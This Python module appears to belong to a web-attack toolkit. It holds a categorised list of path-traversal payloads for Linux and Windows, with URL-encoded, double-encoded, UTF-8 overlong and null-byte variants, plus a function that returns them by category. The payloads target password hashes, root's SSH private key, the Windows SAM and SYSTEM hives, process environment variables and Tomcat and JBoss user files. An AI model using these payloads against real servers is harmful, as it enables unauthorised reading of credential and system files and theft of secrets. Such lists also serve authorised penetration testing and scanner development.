# payloads/traversal.py
"""
Advanced Path Traversal Payloads
- Covers Linux & Windows traversal
- URL encoding, double encoding, UTF-8 tricks
- Absolute paths to sensitive files
- Polyglot traversal sequences
"""

traversal_payloads = {
    "linux": [
        "../../etc/passwd",
        "../../../etc/passwd",
        "../../../../etc/shadow",
        "../../../../var/log/auth.log",
        "../../../../proc/self/environ",
        "../../../../etc/hosts",
        "../../../../root/.ssh/id_rsa",
    ],

    "windows": [
        "..\\..\\..\\..\\windows\\win.ini",
        "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "..\\..\\..\\..\\boot.ini",
        "..\\..\\..\\..\\Windows\\System32\\config\\SAM",
        "..\\..\\..\\..\\Windows\\System32\\config\\SYSTEM",
    ],

    "encoded": [
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd",    # single encoded
        "..%2f..%2f..%2fetc/passwd",
        "..%5c..%5c..%5cwindows%5cwin.ini",   # encoded backslashes
        "..%252f..%252f..%252fetc%252fpasswd", # double encoded
        "%c0%af%c0%ae%c0%af%c0%ae/etc/passwd", # UTF-8 overlong
        "%uff0e%uff0e%u2215etc%u2215passwd",   # Unicode fullwidth
    ],

    "dotless_mixed": [
        "....//....//etc/passwd",
        "..;/..;/..;/etc/passwd",
        "..//..//..//..//windows//win.ini",
        "....\\\\....\\\\windows\\\\win.ini",
        "....////....////etc////passwd",
    ],

    "absolute": [
        "/etc/passwd",
        "/etc/shadow",
        "/etc/hosts",
        "/proc/self/environ",
        "C:\\windows\\win.ini",
        "C:\\windows\\system32\\drivers\\etc\\hosts",
        "C:\\boot.ini",
    ],

    "special": [
        # Nginx/Apache tricks
        "..%00/etc/passwd",             # Null byte truncation
        "/etc/passwd%00.jpg",           # Extension confusion
        "....//....//....//WEB-INF/web.xml",  # Java app config
        "../../../../../tomcat/conf/tomcat-users.xml",
        "../../../../../jboss/server/default/conf/props/jmx-console-users.properties",
    ]
}


def get_traversal_payloads(category: str = None):
    """
    Retrieve traversal payloads by category.
    :param category: optional category ('linux','windows','encoded','dotless_mixed','absolute','special')
    :return: list of payloads
    """
    if category and category in traversal_payloads:
        return traversal_payloads[category]
    return [p for cat in traversal_payloads.values() for p in cat]
